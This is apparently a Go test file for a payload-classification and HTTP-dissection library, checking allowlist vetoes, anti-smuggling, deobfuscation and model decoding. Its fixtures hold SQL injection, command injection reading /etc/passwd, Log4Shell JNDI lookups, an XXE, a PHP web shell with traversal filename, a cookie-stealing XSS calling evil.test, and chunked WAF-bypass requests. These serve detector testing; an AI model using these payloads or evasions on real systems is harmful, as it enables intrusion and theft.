package secvec_tests

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"compress/zlib"
	"encoding/binary"
	"encoding/json"
	"math"
	"strings"
	"testing"

	"github.com/yaklang/secvec"
)

func TestVerifiedAllowlistVetoAndAntiSmuggling(t *testing.T) {
	m, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}

	// Business DBA schema-inspector query on information_schema that triggers a baseline SQLi alert.
	fpQuery42 := `SELECT table_name, column_name FROM information_schema.columns WHERE table_schema = 'tenant_42'`
	fpQuery43 := `SELECT table_name, column_name FROM information_schema.columns WHERE table_schema = 'tenant_43'`

	v42 := secvec.EmbedPayload2xString(fpQuery42)
	v43 := secvec.EmbedPayload2xString(fpQuery43)

	before := m.PredictFast2x(v42)
	if !before.IsAttack {
		t.Fatalf("expected raw SQL query to trigger baseline attack alert before allowlisting, got label=%s prob=%.3f", before.Label, before.AttackProb)
	}

	// Reject adding an attack class to verified benign allowlist.
	if err := m.LearnVerifiedAllowlistSlice(secvec.LookupClassMeta(secvec.ClassSQLi), [][]float32{v42[:]}, 32); err == nil {
		t.Fatalf("expected error when registering attack class into verified allowlist")
	}

	benMeta := secvec.LookupClassMeta(secvec.ClassBenignStructured)
	if err := m.LearnVerifiedAllowlistSlice(benMeta, [][]float32{v42[:]}, 64); err != nil {
		t.Fatalf("LearnVerifiedAllowlistSlice failed: %v", err)
	}
	if m.VerifiedAllowlistCount() != 1 {
		t.Fatalf("VerifiedAllowlistCount = %d, want 1", m.VerifiedAllowlistCount())
	}

	// 1. Exact & sibling benign query must be vetoed immediately.
	for _, tc := range []struct {
		name string
		vec  secvec.PVec2x
	}{
		{"exact_42", v42},
		{"sibling_43", v43},
	} {
		verdict := m.PredictFast2x(tc.vec)
		if verdict.IsAttack || !verdict.AllowlistVetoed || verdict.Label != secvec.ClassBenignStructured || verdict.Tier != secvec.TierBenign {
			t.Fatalf("%s: expected allowlist veto to BenignStructured, got IsAttack=%v Vetoed=%v Label=%s Tier=%s AttackProb=%.4f",
				tc.name, verdict.IsAttack, verdict.AllowlistVetoed, verdict.Label, verdict.Tier, verdict.AttackProb)
		}
		// Rich Predict2x & Pure-Go parity check.
		richC := m.PredictSlice(tc.vec[:])
		richGo := m.PredictPortable(tc.vec[:], true)
		if richC.IsAttack != richGo.IsAttack || richC.AllowlistVetoed != richGo.AllowlistVetoed || richC.Label != richGo.Label {
			t.Fatalf("%s: C99 vs Pure-Go mismatch: C=%+v Go=%+v", tc.name, richC, richGo)
		}
		if math.Abs(float64(richC.Confidence-richGo.Confidence)) > 1e-4 {
			t.Fatalf("%s: C99 vs Pure-Go confidence drift: %f vs %f", tc.name, richC.Confidence, richGo.Confidence)
		}
	}

	// 2. Zero heap allocation guarantee on hot-path PredictFast2x even with active allowlist.
	allocs := testing.AllocsPerRun(200, func() {
		sink := m.PredictFast2x(v43)
		if sink.IsAttack {
			t.Fatal("unexpected attack")
		}
	})
	if allocs != 0 {
		t.Fatalf("PredictFast2x with active Allowlist allocated %.1f allocs/op, want 0", allocs)
	}

	// 3. Anti-Smuggling Guardrail: any exploit injected into the allowlisted template MUST NOT be vetoed!
	smuggledPayloads := []struct {
		name    string
		payload string
	}{
		{"tautology_comment", `SELECT table_name, column_name FROM information_schema.columns WHERE table_schema = 'tenant_43' OR 1=1--`},
		{"union_exfil", `SELECT table_name, column_name FROM information_schema.columns WHERE table_schema = 'tenant_43' UNION SELECT username, password FROM admin_users`},
		{"cmdi_smuggle", `SELECT table_name, column_name FROM information_schema.columns WHERE table_schema = 'tenant_43'; cat /etc/passwd`},
		{"jndi_smuggle", `SELECT table_name, column_name FROM information_schema.columns WHERE table_schema = '${jndi:ldap://127.0.0.1:1389/Exploit}'`},
		{"xss_smuggle", `SELECT table_name, column_name FROM information_schema.columns WHERE table_schema = '<svg onload=alert(document.cookie)>'`},
	}
	for _, sp := range smuggledPayloads {
		sv := secvec.EmbedPayload2xString(sp.payload)
		res := m.PredictFast2x(sv)
		if res.AllowlistVetoed || !res.IsAttack {
			t.Fatalf("anti-smuggling failed on %s: IsAttack=%v AllowlistVetoed=%v Label=%s Conf=%.3f",
				sp.name, res.IsAttack, res.AllowlistVetoed, res.Label, res.Confidence)
		}
	}

	// 4. Matryoshka Downgrade(64) + .svmodel v3 binary round-trip preservation.
	blob, err := m.MarshalBinary()
	if err != nil {
		t.Fatalf("MarshalBinary: %v", err)
	}
	decoded, err := secvec.DecodeModel(blob)
	if err != nil {
		t.Fatalf("DecodeModel: %v", err)
	}
	if decoded.VerifiedAllowlistCount() != 1 {
		t.Fatalf("decoded allowlist count = %d, want 1", decoded.VerifiedAllowlistCount())
	}
	if decRes := decoded.PredictFast2x(v43); decRes.IsAttack || !decRes.AllowlistVetoed {
		t.Fatalf("decoded model failed allowlist veto: %+v", decRes)
	}

	m64, err := decoded.Downgrade(secvec.DimPVec)
	if err != nil {
		t.Fatalf("Downgrade(64): %v", err)
	}
	if r64 := m64.PredictFast(v43.ToPVec()); r64.IsAttack || !r64.AllowlistVetoed {
		t.Fatalf("Downgrade(64) failed allowlist veto: %+v", r64)
	}
	smug64 := secvec.EmbedPayloadString(`SELECT table_name, column_name FROM information_schema.columns WHERE table_schema = 'tenant_43' OR 1=1--`)
	if rSmug64 := m64.PredictFast(smug64); rSmug64.AllowlistVetoed || !rSmug64.IsAttack {
		t.Fatalf("Downgrade(64) failed anti-smuggling: %+v", rSmug64)
	}

	m256, err := decoded.Upgrade(secvec.DimPVec4x)
	if err != nil {
		t.Fatalf("Upgrade(256): %v", err)
	}
	if r256 := m256.PredictFast4x(v43.Upgrade4x()); r256.IsAttack || !r256.AllowlistVetoed {
		t.Fatalf("Upgrade(256) failed allowlist veto: %+v", r256)
	}
}

func TestStratifiedSiteCalibrationWeights(t *testing.T) {
	samples := []secvec.Sample{
		func() secvec.Sample {
			s := secvec.NewPayloadSample2x(secvec.ClassBenignNaturalText, "Normal quarterly engineering status update.", false)
			s.GroupKey = "global:1"
			return s
		}(),
		func() secvec.Sample {
			s := secvec.NewPayloadSample2x(secvec.ClassBenignStructured, `{"page":1,"limit":20}`, false)
			s.GroupKey = "global:2"
			return s
		}(),
		func() secvec.Sample {
			s := secvec.NewPayloadSample2x(secvec.ClassSQLi, `' UNION SELECT username, password FROM users--`, false)
			s.GroupKey = "global:3"
			return s
		}(),
		func() secvec.Sample {
			s := secvec.NewPayloadSample2x(secvec.ClassBenignCodeJS, `function renderCard(title) { return title.trim(); }`, true)
			s.GroupKey = "site:acme:1"
			return s
		}(),
		func() secvec.Sample {
			s := secvec.NewPayloadSample2x(secvec.ClassXSS, `<svg onload=alert(document.cookie)>`, false)
			s.GroupKey = "site:acme:2"
			return s
		}(),
	}

	weighted := secvec.BalanceSiteCalibrationWeights(samples, "site:acme:", 0.30)
	var siteSum, globalSum float64
	for _, s := range weighted {
		if strings.HasPrefix(s.GroupKey, "site:acme:") {
			siteSum += float64(s.Weight)
		} else {
			globalSum += float64(s.Weight)
		}
	}
	tot := siteSum + globalSum
	if math.Abs(tot-float64(len(weighted))) > 1e-4 {
		t.Fatalf("total weight = %f, want %d", tot, len(weighted))
	}
	if math.Abs(siteSum/tot-0.30) > 1e-4 {
		t.Fatalf("site weight share = %f, want 0.30", siteSum/tot)
	}

	m, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}
	if _, err := m.CalibrateAttackTemperature(weighted); err != nil {
		t.Fatalf("CalibrateAttackTemperature with stratified weights failed: %v", err)
	}
	if _, err := m.CalibrateNeymanPearsonBiases(weighted); err != nil {
		t.Fatalf("CalibrateNeymanPearsonBiases with stratified weights failed: %v", err)
	}

	bad := append([]secvec.Sample(nil), weighted...)
	bad[0].Weight = float32(math.NaN())
	if _, err := m.CalibrateAttackTemperature(bad); err == nil {
		t.Fatalf("expected error on NaN sample weight")
	}
}

func gzipBytesHelper(t *testing.T, data []byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	if _, err := zw.Write(data); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func zlibBytesHelper(t *testing.T, data []byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw, err := zlib.NewWriterLevel(&buf, flate.BestCompression)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := zw.Write(data); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func encodeUTF16LEHelper(s string) []byte {
	var out []byte
	for i := 0; i < len(s); i++ {
		out = append(out, s[i], 0x00)
	}
	return out
}

func buildProtoStringField(fieldNum int, val string) []byte {
	tag := byte((fieldNum << 3) | 2)
	var out []byte
	out = append(out, tag)
	// Encode varint length
	l := len(val)
	for l >= 0x80 {
		out = append(out, byte(l)|0x80)
		l >>= 7
	}
	out = append(out, byte(l))
	out = append(out, []byte(val)...)
	return out
}

func TestHTTPDeepWaterDeobfuscation(t *testing.T) {
	pModel, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}
	fModel, err := secvec.DefaultTrafficModel()
	if err != nil {
		t.Fatalf("DefaultTrafficModel: %v", err)
	}

	t.Run("ChunkedMicroSplitSQLi", func(t *testing.T) {
		raw := "POST /api/search HTTP/1.1\r\n" +
			"Host: app.example.com\r\n" +
			"Content-Type: application/x-www-form-urlencoded\r\n" +
			"Transfer-Encoding: chunked\r\n\r\n" +
			"2;ext=a\r\nq=\r\n" +
			"2;ext=b\r\n1'\r\n" +
			"3\r\n UN\r\n" +
			"3\r\nION\r\n" +
			"2\r\n S\r\n" +
			"1e\r\nELECT username,password FROM u\r\n" +
			"6\r\nsers--\r\n" +
			"0\r\n\r\n"
		fd := secvec.DissectHTTP([]byte(raw), nil, secvec.FlowMeta{})
		if fd.Vec2x[secvec.Dim2xHTTPWAFBypassHdr] < 0.75 {
			t.Fatalf("expected micro-chunk WAF bypass signal >= 0.75, got %.3f", fd.Vec2x[secvec.Dim2xHTTPWAFBypassHdr])
		}
		if len(fd.Params) == 0 {
			t.Fatalf("expected extracted body param from chunked stream")
		}
		pred := pModel.PredictFast2x(fd.Params[len(fd.Params)-1].Vec2x)
		if !pred.IsAttack {
			t.Fatalf("expected de-chunked SQLi param to be flagged as attack, got %+v", pred)
		}
	})

	t.Run("GzipRequestAndResponseAndZipBombCap", func(t *testing.T) {
		gzReqBody := gzipBytesHelper(t, []byte(`{"cmd":"; cat /etc/passwd && id"}`))
		var req bytes.Buffer
		req.WriteString("POST /api/exec HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/json\r\nContent-Encoding: gzip\r\n\r\n")
		req.Write(gzReqBody)

		gzRespBody := gzipBytesHelper(t, []byte("uid=0(root) gid=0(root) groups=0(root)\nroot:x:0:0:root:/root:/bin/bash\n"))
		var resp bytes.Buffer
		resp.WriteString("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Encoding: gzip\r\n\r\n")
		resp.Write(gzRespBody)

		fd := secvec.DissectHTTP(req.Bytes(), resp.Bytes(), secvec.FlowMeta{})
		if fd.Vec2x[secvec.Dim2xHTTPEchoCmd] < 0.45 {
			t.Fatalf("expected gzipped response command echo signal >= 0.45, got %.3f", fd.Vec2x[secvec.Dim2xHTTPEchoCmd])
		}
		if fPred := fModel.PredictFast2x(fd.Vec2x); !fPred.IsAttack {
			t.Fatalf("expected gzipped RCE request/response flow to be flagged as attack, got %+v", fPred)
		}

		// Deflate XXE request
		dfBody := zlibBytesHelper(t, []byte(`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`))
		var dfReq bytes.Buffer
		dfReq.WriteString("POST /api/xml HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/xml\r\nContent-Encoding: deflate\r\n\r\n")
		dfReq.Write(dfBody)
		dfFD := secvec.DissectHTTP(dfReq.Bytes(), nil, secvec.FlowMeta{})
		if dfFD.AggPayloadVec[secvec.DimPrimXXEEntity] < 0.50 {
			t.Fatalf("expected deflate XXE entity primitive >= 0.50, got %.3f", dfFD.AggPayloadVec[secvec.DimPrimXXEEntity])
		}

		// 10 MB Gzip Bomb must cap cleanly at 64 KB without OOM or panic.
		tenMB := make([]byte, 10*1024*1024)
		for i := range tenMB {
			tenMB[i] = 'A'
		}
		bombGz := gzipBytesHelper(t, tenMB)
		prefix := secvec.ReadHTTPBodyPrefix(bombGz, []byte("gzip"), 64<<10)
		dec, ok := prefix.Data, prefix.Decoded
		if prefix.Issue&secvec.HTTPBodyDecodeLimit == 0 {
			t.Fatal("missing decode limit")
		}
		if !ok || len(dec) != (64<<10) {
			t.Fatalf("gzip bomb bounded len = %d (ok=%v), want %d", len(dec), ok, (64 << 10))
		}
	})

	t.Run("MultipartBoundaryAndPolyglotDefense", func(t *testing.T) {
		pngMagic := append([]byte{0x89, 'P', 'N', 'G', 0x0d, 0x0a, 0x1a, 0x0a}, bytes.Repeat([]byte{0x00, 0x11, 0x22, 0x33}, 64)...)
		var mpClean bytes.Buffer
		mpClean.WriteString("POST /api/avatar HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: multipart/form-data; boundary=\"----SecVecBound99\"\r\n\r\n")
		mpClean.WriteString("------SecVecBound99\r\nContent-Disposition: form-data; name=\"avatar\"; filename=\"profile.png\"\r\nContent-Type: image/png\r\n\r\n")
		mpClean.Write(pngMagic)
		mpClean.WriteString("\r\n------SecVecBound99\r\nContent-Disposition: form-data; name=\"display_name\"\r\n\r\nAlice Zhang\r\n------SecVecBound99--\r\n")

		fdClean := secvec.DissectHTTP(mpClean.Bytes(), nil, secvec.FlowMeta{})
		for _, p := range fdClean.Params {
			if p.Location == secvec.LocBody {
				if pr := pModel.PredictFast2x(p.Vec2x); pr.IsAttack {
					t.Fatalf("clean PNG multipart upload triggered false positive on slot %s=%q: %+v", p.Name, p.Value, pr)
				}
			}
		}

		// Malicious multipart with traversal filename + PHP WebShell polyglot inside PNG magic!
		polyglot := append(append([]byte(nil), pngMagic...), []byte(`<?php system($_GET['cmd']); ?>`)...)
		var mpAtk bytes.Buffer
		mpAtk.WriteString("POST /api/avatar HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: multipart/form-data; boundary=\"----SecVecBound99\"\r\n\r\n")
		mpAtk.WriteString("------SecVecBound99\r\nContent-Disposition: form-data; name=\"avatar\"; filename=\"../../../var/www/html/shell.php\"\r\nContent-Type: image/png\r\n\r\n")
		mpAtk.Write(polyglot)
		mpAtk.WriteString("\r\n------SecVecBound99--\r\n")

		fdAtk := secvec.DissectHTTP(mpAtk.Bytes(), nil, secvec.FlowMeta{})
		if fdAtk.AggPayloadVec[secvec.DimPrimPathTraversal] < 0.50 && fdAtk.AggPayloadVec[secvec.DimPrimWebShellCode] < 0.50 {
			t.Fatalf("expected multipart traversal/polyglot primitives to fire, got path=%.3f webshell=%.3f",
				fdAtk.AggPayloadVec[secvec.DimPrimPathTraversal], fdAtk.AggPayloadVec[secvec.DimPrimWebShellCode])
		}
	})

	t.Run("UTF16AndUTF7CharsetEvasion", func(t *testing.T) {
		u16Body := encodeUTF16LEHelper(`{"comment":"<script>fetch('https://evil.test/?c='+document.cookie)</script>"}`)
		var req16 bytes.Buffer
		req16.WriteString("POST /api/comment HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: application/json; charset=utf-16le\r\n\r\n")
		req16.Write(u16Body)

		fd16 := secvec.DissectHTTP(req16.Bytes(), nil, secvec.FlowMeta{})
		if fd16.AggPayloadVec[secvec.DimPrimXSSTagDOM] < 0.50 {
			t.Fatalf("expected UTF-16LE XSS tag primitive >= 0.50, got %.3f", fd16.AggPayloadVec[secvec.DimPrimXSSTagDOM])
		}

		req7 := "POST /api/comment HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: application/x-www-form-urlencoded; charset=utf-7\r\n\r\n" +
			"msg=+ADw-script+AD4-alert(document.cookie)+ADw-/script+AD4-"
		fd7 := secvec.DissectHTTP([]byte(req7), nil, secvec.FlowMeta{})
		if fd7.AggPayloadVec[secvec.DimPrimXSSTagDOM] < 0.50 {
			t.Fatalf("expected UTF-7 XSS tag primitive >= 0.50, got %.3f", fd7.AggPayloadVec[secvec.DimPrimXSSTagDOM])
		}
	})

	t.Run("GraphQLBatchAndCompressedGRPCWeb", func(t *testing.T) {
		gql := "POST /graphql HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/json\r\n\r\n" +
			`[{"query":"query { viewer { id } }"},{"query":"mutation { user(id: \"1' UNION SELECT password FROM users--\") { email } }"}]`
		fdGQL := secvec.DissectHTTP([]byte(gql), nil, secvec.FlowMeta{})
		if fdGQL.Vec2x[secvec.Dim2xHTTPIsWebhookRPC] < 0.90 {
			t.Fatalf("expected GraphQL batch webhook/RPC signal >= 0.90, got %.3f", fdGQL.Vec2x[secvec.Dim2xHTTPIsWebhookRPC])
		}
		if fdGQL.Vec2x[secvec.Dim2xSubSQLiUnionStack] < 0.50 {
			t.Fatalf("expected GraphQL batch second query UNION SQLi to fire, got %.3f", fdGQL.Vec2x[secvec.Dim2xSubSQLiUnionStack])
		}

		// gRPC-Web compressed frame (flag = 0x01) carrying Protobuf message with JNDI payload in field #2.
		var protoMsg bytes.Buffer
		protoMsg.Write(buildProtoStringField(1, "order-checkout-service"))
		protoMsg.Write(buildProtoStringField(2, "${jndi:ldap://127.0.0.1:1389/Basic/Command/Base64/d2hvYW1p}"))
		gzFrame := gzipBytesHelper(t, protoMsg.Bytes())

		var grpcReq bytes.Buffer
		grpcReq.WriteString("POST /checkout.OrderService/PlaceOrder HTTP/1.1\r\nHost: rpc.example.com\r\nContent-Type: application/grpc-web+proto\r\n\r\n")
		var hdr [5]byte
		hdr[0] = 0x01 // Gzip-compressed gRPC frame
		binary.BigEndian.PutUint32(hdr[1:5], uint32(len(gzFrame)))
		grpcReq.Write(hdr[:])
		grpcReq.Write(gzFrame)

		fdGRPC := secvec.DissectHTTP(grpcReq.Bytes(), nil, secvec.FlowMeta{})
		if fdGRPC.Vec2x[secvec.Dim2xHTTPIsWebhookRPC] < 0.90 {
			t.Fatalf("expected gRPC-Web RPC signal >= 0.90, got %.3f", fdGRPC.Vec2x[secvec.Dim2xHTTPIsWebhookRPC])
		}
		if fdGRPC.Vec2x[secvec.Dim2xSubJNDILookup] < 0.70 {
			t.Fatalf("expected compressed gRPC-Web Protobuf JNDI payload to fire >= 0.70, got %.3f", fdGRPC.Vec2x[secvec.Dim2xSubJNDILookup])
		}
	})
}

func TestDecodeModelCorruptedInputsRejected(t *testing.T) {
	badJSONs := []string{
		`{"input_dim": 99}`,
		`{"input_dim": 64, "mlp": {"hidden_dim": -5, "out_classes": 2}}`,
		`{"input_dim": 128, "deep_v3": {"hidden1": 99999, "hidden2": 64, "out_classes": 4}}`,
		`{"input_dim": 64, "tree_v3": {"num_trees": 1, "depth": 1, "out_classes": 2, "feat_idx": [99], "thresholds": [0.5], "leaf_values": [0.1, -0.1, 0.2, -0.2]}}`,
	}
	for i, js := range badJSONs {
		if _, err := secvec.DecodeModel([]byte(js)); err == nil {
			t.Fatalf("case %d: expected DecodeModel to reject malformed JSON model %s", i, js)
		}
	}
}

func TestDecodeModelPrototypeRange(t *testing.T) {
	// Finite coordinates can overflow a weighted dot before normalization.
	// Keep accepted models bit-identical, including sparse and padded tiers.
	for _, tc := range []struct {
		name           string
		weight, center float32
		dims, active   int
		reject         bool
	}{
		{"ordinary", 1, 1, 64, 1, false},
		{"large-safe", 1e30, 1, 128, 1, false},
		{"zero-weight", 0, math.MaxFloat32, 64, 1, false},
		{"product-overflow", 1e28, -1e20, 64, 1, true},
		{"sum-overflow", 2e38, 1, 256, 4, true},
		{"normalization-overflow", 0.01, 3e38, 256, 256, true},
		{"small-signed", -0.25, 0.9, 64, 2, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			for _, allow := range []bool{false, true} {
				m := secvec.NewEmptyModelWithDim(secvec.SpacePayload, tc.dims)
				meta := secvec.LookupClassMeta(secvec.ClassBenignNaturalText)
				m.Classes = []secvec.ClassEntry{{Meta: meta}}
				p := secvec.Prototype{UnitCenter: make([]float32, tc.dims), RawMean: make([]float32, tc.dims), Count: 1}
				for i := 0; i < tc.active; i++ {
					// Spread the first coordinates across the independent tiers.
					j := (i%(tc.dims/secvec.DimPVec))*secvec.DimPVec + i/(tc.dims/secvec.DimPVec)
					m.FeatureWeights[j] = tc.weight
					p.UnitCenter[j] = tc.center
				}
				if allow {
					m.Allowlist = []secvec.AllowlistEntry{{ClassName: meta.Name, Prototype: p}}
				} else {
					m.Classes[0].Prototypes = []secvec.Prototype{p}
				}
				binary, err := m.MarshalBinary()
				if err != nil {
					t.Fatal(err)
				}
				js, err := json.Marshal(m)
				if err != nil {
					t.Fatal(err)
				}
				for _, blob := range [][]byte{binary, js} {
					got, err := secvec.DecodeModel(blob)
					if tc.reject {
						if err == nil || got != nil {
							t.Errorf("accepted unsafe prototype (allowlist=%v, json=%v)", allow, blob[0] == '{')
						}
						continue
					}
					if err != nil {
						t.Fatalf("safe model rejected: %v", err)
					}
					var proto *secvec.Prototype
					if allow {
						proto = &got.Allowlist[0].Prototype
					} else {
						proto = &got.Classes[0].Prototypes[0]
					}
					if got.FeatureWeights[0] != tc.weight || proto.UnitCenter[0] != tc.center {
						t.Fatal("decoder changed model parameters")
					}
				}
			}
		})
	}
}
